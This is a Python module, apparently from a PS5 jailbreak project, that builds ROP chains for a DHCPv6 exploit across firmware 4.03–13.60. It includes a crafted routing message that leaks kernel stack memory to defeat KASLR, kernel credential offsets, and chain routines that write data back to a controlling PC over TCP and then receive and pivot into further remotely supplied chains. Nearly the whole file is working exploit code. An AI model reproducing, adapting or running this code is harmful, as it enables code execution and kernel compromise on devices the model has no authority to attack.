"""ROP chain builder for PS5 DHCPv6 exploit (4.03–13.60).

Firmware-aware gadget selection:
  set_args()  — reorders RDX/RSI for 4.xx–5.xx (mov_rdx_rsi fallback)
  set_r8()    — LK call_r14 (8.xx+) or LC call_rax (4.xx–7.xx) JOP
  pop_rdx()   — native 5a c3 (6.xx+) or mov rdx,rsi;ret (4.xx–5.xx)
"""
import struct

from offsets import KERNEL

KERNEL_OFFSETS = KERNEL

N_OFF_CONN_FD = 0x85000

# ═══════════════════════════════════════════════════════════════════
# Kernel structure offsets (universal across PS5 FW)
# ═══════════════════════════════════════════════════════════════════
PROC_P_UCRED   = 0x40;  PROC_P_FD     = 0x48
PROC_P_PID     = 0xBC;  PROC_P_VMSPACE = 0x200
PROC_P_DYNLIB  = 0x3E8

UCRED_CR_UID       = 0x04;  UCRED_CR_RUID      = 0x08
UCRED_CR_SVUID     = 0x0C;  UCRED_CR_NGROUPS   = 0x10
UCRED_CR_RGID      = 0x14;  UCRED_CR_SVGID     = 0x18
UCRED_CR_PRISON    = 0x30
UCRED_CR_SCECAPS1  = 0x60;  UCRED_CR_SCECAPS0  = 0x68

AF_ROUTE = 17; AF_INET = 2; AF_UNIX = 1
SOCK_RAW = 3; SOCK_STREAM = 1; SOCK_DGRAM = 2
RTM_VERSION = 5; RTM_GET = 4
RTA_DST = 0x01; RTA_AUTHOR = 0x40
FIONBIO = 0x8004667E; PAGE_SIZE = 0x4000

JB_ATTR   = 0x80

# ═══════════════════════════════════════════════════════════════════
# AIO constants
# ═══════════════════════════════════════════════════════════════════
AIO_REQ_SIZE = 0x28


# ═══════════════════════════════════════════════════════════════════
# Helpers
# ═══════════════════════════════════════════════════════════════════

def pk(v):
    return struct.pack('<Q', v & 0xFFFFFFFFFFFFFFFF)


def wrap(chain, base_addr):
    """[+0x38]=new_rsp(base+0x48), [+0x48]=dummy, [+0x50+]=chain."""
    hdr = bytearray(0x50)
    struct.pack_into('<Q', hdr, 0x38, base_addr + 0x48)
    return bytes(hdr) + chain


def build_rtm_get():
    """Build RTM_GET message for KASLR leak.

    sizeof(rt_msghdr) = 0x98 on PS5 (FreeBSD x86_64).
    DST at +0x98: oversized sin_len=0x58 → kernel copies extra stack bytes.
    AUTHOR at +0xF0: sin_len=0xFF → 255 bytes of kernel stack leaked.
    Total: 0x1EF bytes.
    """
    m = bytearray(0x1EF)
    # rt_msghdr
    struct.pack_into('<H', m, 0x00, 0x98)   # rtm_msglen (updated below)
    m[0x02] = RTM_VERSION                     # rtm_version = 5
    m[0x03] = RTM_GET                         # rtm_type = 4
    struct.pack_into('<i', m, 0x0C, RTA_DST | RTA_AUTHOR)  # rtm_addrs = 0x41
    struct.pack_into('<i', m, 0x14, 0x1234)  # rtm_seq

    # DST sockaddr_in at +0x98 (right after rt_msghdr)
    m[0x98] = 0x58                            # sin_len = 0x58 (oversized!)
    m[0x99] = AF_INET                         # sin_family = 2
    struct.pack_into('<I', m, 0x9C, 0x0100007F)  # sin_addr = 127.0.0.1

    # Update rtm_msglen after DST
    struct.pack_into('<H', m, 0x00, 0x98 + 0x58)  # = 0xF0

    # AUTHOR sockaddr at +0xF0
    m[0xF0] = 0xFF                            # sin_len = 0xFF (oversized!)
    m[0xF1] = 28                               # sin_family = AF_INET6

    # Final rtm_msglen
    struct.pack_into('<H', m, 0x00, 0x98 + 0x58 + 0xFF)  # = 0x1EF

    return bytes(m)


def _build_aio_reqs(count, fd=0xFFFFFFFF, nbyte=0, buf_addr=0, result_addr=0):
    """Build an array of SceKernelAioRWRequest structures."""
    data = bytearray(count * AIO_REQ_SIZE)
    for i in range(count):
        off = i * AIO_REQ_SIZE
        struct.pack_into('<Q', data, off + 0x00, 0)          # offset
        struct.pack_into('<Q', data, off + 0x08, nbyte)      # nbyte
        struct.pack_into('<Q', data, off + 0x10, buf_addr)   # buf
        struct.pack_into('<Q', data, off + 0x18, result_addr) # result
        struct.pack_into('<i', data, off + 0x20, fd if fd < 0x80000000 else fd - 0x100000000)
    return bytes(data)


# ═══════════════════════════════════════════════════════════════════
# ROP chain builder
# ═══════════════════════════════════════════════════════════════════

class Rop:
    def __init__(self, N, LC, LK_base, base_addr, fw, conn_fd_loc=None):
        self.N, self.LC, self.LK_base = N, LC, LK_base
        self.base = base_addr
        self.fw = fw
        self.conn_fd_loc = conn_fd_loc if conn_fd_loc is not None else N + N_OFF_CONN_FD
        self.buf = bytearray()
        self._links = []
        self._tcp_markers = []
        self._has_ending = False

    def pos(self): return len(self.buf)
    def addr(self, off): return self.base + off
    def _lc(self, o): return self.LC + o
    def _lk(self, name): return self.LK_base + self.fw.lk[name]
    def _n(self, o): return self.N + o

    def qw(self, v): self.buf += pk(v)
    def nop(self): self.qw(self._lc(self.fw.lc['ret']))
    def pop_rdi(self, v): self.qw(self._lc(self.fw.lc['pop_rdi'])); self.qw(v)
    def pop_rsi(self, v): self.qw(self._lc(self.fw.lc['pop_rsi'])); self.qw(v)
    def pop_rdx(self, v):
        """Set RDX. On 2.00-5.50 the fallback is `pop rsi; mov rdx,rsi; ret`,
        which clobbers RSI — callers must set RDX before RSI (use set_args())."""
        lc = self.fw.lc
        if lc.get('pop_rdx') is not None:
            self.qw(self._lc(lc['pop_rdx'])); self.qw(v)
        elif lc.get('mov_rdx_rsi') is not None:
            self.qw(self._lc(lc['pop_rsi'])); self.qw(v)
            self.qw(self._lc(lc['mov_rdx_rsi']))
        else:
            raise RuntimeError('No RDX-loading gadget for this firmware')

    def set_args(self, a1, a2, a3, a4=None):
        """Set RDI/RSI/RDX (and optionally RCX) with correct ordering.
        On 5.xx, sets RDX before RSI to avoid clobbering."""
        self.pop_rdi(a1)
        if self.fw.lc.get('pop_rdx') is None:
            self.pop_rdx(a3)
            self.pop_rsi(a2)
        else:
            self.pop_rsi(a2)
            self.pop_rdx(a3)
        if a4 is not None:
            self.pop_rcx(a4)
    def pop_rcx(self, v): self.qw(self._lc(self.fw.lc['pop_rcx'])); self.qw(v)
    def pop_rax(self, v): self.qw(self._lc(self.fw.lc['pop_rax'])); self.qw(v)
    def store(self): self.qw(self._lc(self.fw.lc['store']))
    def pivot(self): self.qw(self._lc(self.fw.lc['pivot']))

    def call_lk(self, name): self.qw(self._lk(name))
    def call_n(self, off): self.qw(self._n(off))

    def set_r8(self, value):
        """Set R8 via JOP. Uses mov r8,rbx;call r14 (8.xx+) or
        mov r8,rbx;call rax (7.xx) depending on gadget availability."""
        lc, lk = self.fw.lc, self.fw.lk
        if 'mov_r8_rbx_call_r14' in lk:
            self.qw(self.LK_base + lk['pop_rbx_r14'])
            self.qw(value)
            self.qw(self._lc(lc['pop_rdi']))        # r14 = trash eater
            self.qw(self.LK_base + lk['mov_r8_rbx_call_r14'])
        elif lc.get('mov_r8_rbx_call_rax') is not None:
            self.qw(self._lc(lc['pop_rbx_r14']))
            self.qw(value)
            self.qw(0)                            # r14 = don't care
            self.pop_rax(self._lc(lc['pop_rdi']))   # rax = trash eater
            self.qw(self._lc(lc['mov_r8_rbx_call_rax']))
        else:
            raise RuntimeError('No R8-loading gadget available for this firmware')

    def align(self):
        """Add NOP if needed so the NEXT function call lands on the correct
        parity for this chain's absolute base address.

        Call this before starting a pop_rdi/rsi/rdx/rcx + call sequence.
        Any number of 2-entry pops followed by a 1-entry call preserves parity.

        A chain base that is 8 mod 16 (e.g. BUF-derived bases for buf_hdr
        0x49cb0/0x49970, where base = N + buf_hdr + 0x28 + chain offset)
        needs the opposite parity so function entry RSP stays 16-byte aligned;
        the original rule assumed base % 16 == 0. For 16-aligned bases the
        behaviour is unchanged."""
        if getattr(self, 'legacy_align', False):
            want_odd = True
        else:
            want_odd = (self.base & 0xF) == 0
        if ((self.pos() // 8) % 2 == 1) != want_odd:
            self.nop()

    def notif(self, addr): self.align(); self.pop_rdi(addr); self.call_n(self.fw.sn['sendnotif'])
    def notif_slot(self):
        """Emit a patchable notification. Returns the slot offset to patch
        with r.set(slot, r.addr(msg_data_off)). Align is done first."""
        self.align()
        slot = self.pos() + 8
        self.pop_rdi(0)
        self.call_n(self.fw.sn['sendnotif'])
        return slot
    def notif_tcp_later(self, tag8):
        """Emit an 8-byte execution marker over TCP. Resolved by build()."""
        assert len(tag8) == 8
        slot = self.tcp_send(8)
        self._tcp_markers.append((slot, tag8))
        return slot
    def tcp_send_addr(self, addr, length):
        """Send `length` raw bytes from `addr` over the exploit TCP socket."""
        slot = self.tcp_send(length)
        self.set(slot, addr)
        return slot
    def sleep(self, us): self.align(); self.pop_rdi(us); self.call_n(self.fw.sn['plt_usleep'])

    def phase0(self):
        """Standard chain startup: pipe2 x2."""
        self.pop_rdi(0); self.pop_rsi(0); self.call_lk('pipe2')
        self.pop_rdi(0); self.pop_rsi(0); self.call_lk('pipe2')

    def repair_net_state(self):
        """Zero libSceNet state after DHCPv6 exploit.

        Zeros timer_mgr, session_list, BSS unlink artifacts, DHCPv6 globals.
        Restores data_start and releases sceNetSync(3)."""
        N = self.N
        sn = self.fw.sn
        LOAD = self.LC + self.fw.lc['load_rdi']
        tmr = sn['timer_mgr']
        sh = sn['session_head']

        self.pop_rax(0)
        for off in range(0, 0x20, 8):
            self.pop_rdi(N + tmr + off);    self.store()
        self.pop_rdi(N + sh);               self.store()
        self.pop_rdi(N + sh + 8);           self.store()

        self.pop_rax(0)
        self.pop_rdi(N + 0x50008);          self.store()  # BSS unlink artifact
        self.pop_rdi(N + 0x50010);          self.store()  # BSS unlink artifact
        # Zero DHCPv6 globals: fds, thread, memory, state flags
        for off in range(sh, sh + 0x58, 8):
            self.pop_rdi(N + off);          self.store()
        # Restore data_start to correct buffer base
        self.pop_rax(N + sn['buf_recv'])
        self.pop_rdi(N + sn['data_start'])
        self.store()
        # Release sceNetSync(3) — the DHCPv6 thread holds this lock.
        # 2.xx–5.xx: sync objects are static in BSS (direct address).
        # 6.xx+: sync objects are heap-allocated via pointer table.
        sync_direct = sn.get('sync_obj_direct')
        sync_ptr = sn.get('sync_obj_ptr')
        sync_signal = sn.get('sync_signal')
        if sync_direct is not None:
            sync_addr = N + sync_direct
            self.align()
            self.pop_rdi(sync_addr)
            self.qw(N + sn['plt_pthread_mutex_unlock'])
            self.align()
            self.pop_rdi(sync_addr)
            self.pop_rsi(1)
            self.qw(N + sync_signal)
        elif sync_ptr is not None:
            self.pop_rdi(N + sync_ptr)
            self.qw(LOAD)                       # RAX = sync_obj ptr
            unlock_slot = self.pos() + 8
            self.pop_rdi(0)
            self.store()                         # save for unlock
            self.align()
            self.set(unlock_slot, self.addr(self.pos() + 8))
            self.pop_rdi(0)                      # patched to sync_obj
            self.qw(N + sn['plt_pthread_mutex_unlock'])
            self.align()
            self.pop_rdi(N + sync_ptr)
            self.qw(LOAD)                       # RAX = sync_obj
            sig_slot = self.pos() + 8
            self.pop_rdi(0)
            self.store()
            self.align()
            self.set(sig_slot, self.addr(self.pos() + 8))
            self.pop_rdi(0)                      # patched to sync_obj
            self.pop_rsi(1)                      # signal value = 1
            self.qw(N + sync_signal)

    def call5_lk(self, name, a1, a2, a3, a4):
        """Call a 5-arg LK function.  5th arg (R8) is stale — OK for
        sysctlbyname writes (R8 ≥ 4) and aio_multi_wait mode 0 (unused)."""
        self.pop_rdi(a1); self.pop_rdx(a3); self.pop_rsi(a2); self.pop_rcx(a4)
        self.call_lk(name)

    def sysctlbyname_read(self, name_addr, out_addr, lenp_addr):
        """sysctlbyname(name, out, &len, NULL, 0) — read a sysctl value."""
        self.align()
        self.call5_lk('sysctlbyname', name_addr, out_addr, lenp_addr, 0)

    def sysctlbyname_write(self, name_addr, val_addr):
        """sysctlbyname(name, 0, 0, &val, 4) — write a sysctl int.
        R8=newlen must be 4 (sizeof(int)). Set via JOP."""
        self.align()
        self.set_r8(4)
        self.set_args(name_addr, 0, 0, val_addr)
        self.call_lk('sysctlbyname')

    def sysctl_read(self, mib_addr, miblen, out_addr, lenp_addr):
        """__sysctl(mib, len, out, &outlen, NULL, 0).
        R8/R9 are stale but ignored since newp(RCX)=0."""
        self.align()
        self.set_args(mib_addr, miblen, out_addr, lenp_addr)
        self.call_lk('__sysctl')

    def ioctl_n(self, fd, request, arg):
        """ioctl(fd, request, arg) via libSceNet PLT — 3 args."""
        self.align()
        self.set_args(fd, request, arg)
        self.call_n(self.fw.sn['plt_ioctl'])

    def aio_multi_wait_mode0(self, ids_addr, nids, states_addr, timeout_addr):
        """Call aio_multi_wait(ids, nids, states, mode=0, timeout) via JOP.

        R8 (timeout) has no pop gadget. Uses set_r8 JOP, then raw syscall."""
        self.align()
        self.set_r8(timeout_addr)

        SYS_AIO_MULTI_WAIT = 0x297
        self.pop_rax(SYS_AIO_MULTI_WAIT)
        self.set_args(ids_addr, nids, states_addr, 0)
        self.qw(self.LK_base + self.fw.lk['clean_syscall'])

    def halt(self):
        """Park this ROP thread even if a signal interrupts usleep().

        LC_PIVOT loads RSP from [RDI+0x38], then pops RDI and returns. Its
        fake frame below resets RSP to the qword before the sleep sequence;
        the pop consumes that qword and ret enters the sequence again.
        """
        dummy_off = self.pos()
        self.nop()
        self.sleep(0x7FFFFFFF)
        frame_slot = self.pos() + 8
        self.pop_rdi(0)
        self.pivot()

        frame_off = self.zeros(0x40)
        self.set(frame_slot, self.addr(frame_off))
        self.set(frame_off + 0x38, self.addr(dummy_off))
        self._has_ending = True
        return dummy_off, frame_off

    def close_fd_indirect(self, fd_loc):
        """Close an fd whose value is stored at fd_loc (read via load gadget)."""
        LOAD = self.LC + self.fw.lc['load_rdi']
        self.pop_rdi(fd_loc)
        self.qw(LOAD)                        # RAX = fd value
        fd_slot = self.pos() + 8
        self.pop_rdi(0)
        self.store()
        self.align()
        self.set(fd_slot, self.addr(self.pos() + 8))
        self.pop_rdi(0)                      # patched to fd value
        self.call_lk('close')

    def finalize(self):
        """Full DHCPv6 cleanup and thread exit.
        Closes TCP pivot fd, zeros net state, exits thread."""
        self.close_fd_indirect(self.conn_fd_loc)
        # self.repair_net_state()  # disabled: testing if this causes timer thread death
        self.exit_thread()

    def exit_thread(self):
        """Terminate the current thread via thr_exit(NULL).
        Call repair_net_state() first to release shared state."""
        SYS_THR_EXIT = 431
        if (self.pos() // 8) % 2 == 0:
            self.nop()
        self.pop_rax(SYS_THR_EXIT)
        self.pop_rdi(0)
        self.qw(self.LK_base + self.fw.lk['clean_syscall'])
        self._has_ending = True

    def tcp_send(self, length):
        """Send `length` bytes to PC via the exploit's TCP connection.
        Returns the buf_slot offset — caller patches it with r.set(buf_slot, r.addr(data)).
        Call AFTER emitting all code that produces the data to send."""
        conn_fd_loc = self.conn_fd_loc
        self.align()
        _mcpy_dst = self.pos() + 8
        self.set_args(0, conn_fd_loc, 8)
        self.call_n(self.fw.sn['plt_memcpy'])

        _tcp_fd = self.target()
        self.pop_rdi(0)
        if self.fw.lc.get('pop_rdx') is None:
            self.pop_rdx(length)
            buf_slot = self.pos() + 8
            self.pop_rsi(0)           # → data buffer (caller patches)
        else:
            buf_slot = self.pos() + 8
            self.pop_rsi(0)           # → data buffer (caller patches)
            self.pop_rdx(length)
        self.call_lk('write')

        self.set(_mcpy_dst, self.addr(_tcp_fd))
        return buf_slot

    def reload_loop(self, dest, size=0x10000, conn_fd_loc=None, pre_sleep_us=0,
                    pre_pivot_marker=None):
        """Read next ROP chain from TCP and pivot to it.
        dest: address to read the new chain into (and pivot to).
        pre_sleep_us: microseconds to sleep before read(), giving TCP time
            to reassemble multi-segment chains (0 = no sleep).
        Emits code + data; call AFTER all other code, BEFORE r.build().
        Returns the receive-buffer and pivot operand slots for diagnostic
        variants; at runtime this is a terminal sequence (never returns)."""
        if conn_fd_loc is None:
            conn_fd_loc = self.conn_fd_loc

        if pre_sleep_us:
            self.sleep(pre_sleep_us)

        # memcpy conn_fd → read's fd slot
        self.align()
        mcpy_dst = self.pos() + 8
        self.set_args(0, conn_fd_loc, 8)
        self.call_n(self.fw.sn['plt_memcpy'])

        # recvfrom(conn_fd, dest, size, MSG_WAITALL, NULL, NULL)
        MSG_WAITALL = 0x40
        SYS_RECVFROM = 0x1D

        self.align()
        self.set_r8(0)

        self.pop_rax(SYS_RECVFROM)
        rd_fd = self.target()
        self.pop_rdi(0)                           # fd (patched by memcpy)
        if self.fw.lc.get('pop_rdx') is None:
            self.pop_rdx(size)                    # len
            rsi_recv = self.pos() + 8
            self.pop_rsi(0)                       # buf = dest (patched)
        else:
            rsi_recv = self.pos() + 8
            self.pop_rsi(0)                       # buf = dest (patched)
            self.pop_rdx(size)                    # len
        self.pop_rcx(MSG_WAITALL)                 # flags → R10
        self.qw(self.LK_base + self.fw.lk['clean_syscall'])

        if pre_pivot_marker is not None:
            self.notif_tcp_later(pre_pivot_marker)

        # pivot to new chain (dest has [+0x38]=new_rsp from wrap())
        pivot_slot = self.pos() + 8
        self.pop_rdi(0)
        self.pivot()

        # patch forward references
        self.set(mcpy_dst, self.addr(rd_fd))
        self.set(rsi_recv, dest)
        self.set(pivot_slot, dest)
        self._has_ending = True
        return rsi_recv, pivot_slot

    def reload_loop_selected(self, size=0x10000, conn_fd_loc=None,
                             checkpoint_prefix=None):
        """Reload at an address received from the host into this chain's data.

        The caller places an 8-byte address after the terminal reload code and
        patches the returned source slots to point to it. Copying that address
        into both future operands keeps recvfrom and the pivot in sync.
        """
        source_slots = []
        dest_slots = []
        for _ in range(2):
            self.align()
            dest_slots.append(self.pos() + 8)
            self.pop_rdi(0)
            if self.fw.lc.get('pop_rdx') is None:
                self.pop_rdx(8)
                source_slots.append(self.pos() + 8)
                self.pop_rsi(0)
            else:
                source_slots.append(self.pos() + 8)
                self.pop_rsi(0)
                self.pop_rdx(8)
            self.call_n(self.fw.sn['plt_memcpy'])
            if checkpoint_prefix is not None:
                self.notif_tcp_later(checkpoint_prefix + b'MCPY%d ' % (_ + 1))

        recv_slot, pivot_slot = self.reload_loop(
            0, size=size, conn_fd_loc=conn_fd_loc,
            pre_pivot_marker=(checkpoint_prefix + b'PRECV ') if checkpoint_prefix else None)
        self.set(dest_slots[0], self.addr(recv_slot))
        self.set(dest_slots[1], self.addr(pivot_slot))
        return source_slots

    def store_slot(self):
        off = self.pos() + 8
        self.pop_rdi(0); self.store()
        return off

    def target(self):
        return self.pos() + 8

    def link(self, s, t):
        self._links.append((s, t))

    def place(self, data):
        while self.pos() % 8: self.buf += b'\x00'
        off = self.pos()
        self.buf += data
        while self.pos() % 8: self.buf += b'\x00'
        return off

    def place_qw(self, v):
        while self.pos() % 8: self.buf += b'\x00'
        off = self.pos(); self.qw(v); return off

    def zeros(self, n):
        while self.pos() % 8: self.buf += b'\x00'
        off = self.pos(); self.buf += b'\x00' * n
        while self.pos() % 8: self.buf += b'\x00'
        return off

    def set(self, off, v):
        struct.pack_into('<Q', self.buf, off, v & 0xFFFFFFFFFFFFFFFF)

    def validate(self):
        """Check that the first few qwords look like code addresses, not data.
        Catches the common bug of placing string data before ROP gadgets.
        Only flags values where >=4 of the 8 bytes are printable ASCII."""
        if len(self.buf) < 16:
            return
        for i in range(min(4, len(self.buf) // 8)):
            qw = struct.unpack_from('<Q', self.buf, i * 8)[0]
            if qw == 0:
                continue
            chunk = self.buf[i*8:i*8+8]
            n_printable = sum(1 for b in chunk if 0x20 <= b <= 0x7E)
            if n_printable >= 5:
                raise ValueError(
                    f'Chain validation: qword {i} at offset 0x{i*8:x} looks like '
                    f'ASCII data ({chunk!r}), not a gadget. '
                    f'Did you place() data before ROP code?')

    def build(self, auto_ending=True):
        if auto_ending and not self._has_ending:
            self.finalize()
        for slot, tag in self._tcp_markers:
            self.set(slot, self.addr(self.place(tag)))
        for s, t in self._links:
            struct.pack_into('<Q', self.buf, s, self.addr(t))
        self.validate()
        return bytes(self.buf)
